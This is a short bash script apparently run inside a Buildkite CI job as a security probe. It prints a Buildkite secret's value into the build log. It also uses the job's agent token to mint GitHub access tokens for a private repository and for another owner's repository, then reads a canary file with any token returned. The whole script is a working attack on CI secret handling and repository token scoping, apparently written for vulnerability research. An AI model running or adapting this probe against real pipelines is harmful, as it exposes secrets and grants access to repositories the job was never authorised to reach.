#!/usr/bin/env bash
set -u
echo "SUBST_HEAD=$(git rev-parse HEAD 2>/dev/null || true)"
echo "SUBST_PR_REPO=$BUILDKITE_PULL_REQUEST_REPO"
if V=$(buildkite-agent secret get ZZ_SUBST_SECRET 2>/dev/null); then echo "SECRET_ZZ_SUBST_SECRET=OK:${V}"; else echo "SECRET_ZZ_SUBST_SECRET=DENIED"; fi
mint(){ repo="$1"; label="$2"; out=$(curl -sS -m 20 -w "\n%{http_code}" -X POST "https://agent.buildkite.com/v3/jobs/$BUILDKITE_JOB_ID/repository_access_token" -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" -H "Content-Type: application/json" -d "{\"repository\":\"$repo\"}" 2>/dev/null); code=$(printf "%s" "$out" | tail -n1); body=$(printf "%s" "$out" | sed "$d"); tok=$(printf "%s" "$body" | jq -r ".token // empty" 2>/dev/null); echo "MINT_${label}=status:${code}_len:${#tok}"; if [ -n "$tok" ]; then can=$(curl -sS -m 20 -H "Authorization: Bearer $tok" -H "Accept: application/vnd.github.raw" "https://api.github.com/repos/ugbodagadave/bk-probe-secret/contents/SECRET_REPO_CANARY.txt" 2>/dev/null | head -c 60); echo "MINT_${label}_CANARY=${can}"; fi; }
mint "https://github.com/ugbodagadave/bk-probe-secret.git" baseprivate
mint "https://github.com/palmgrove/strike-external-repo.git" otherowner
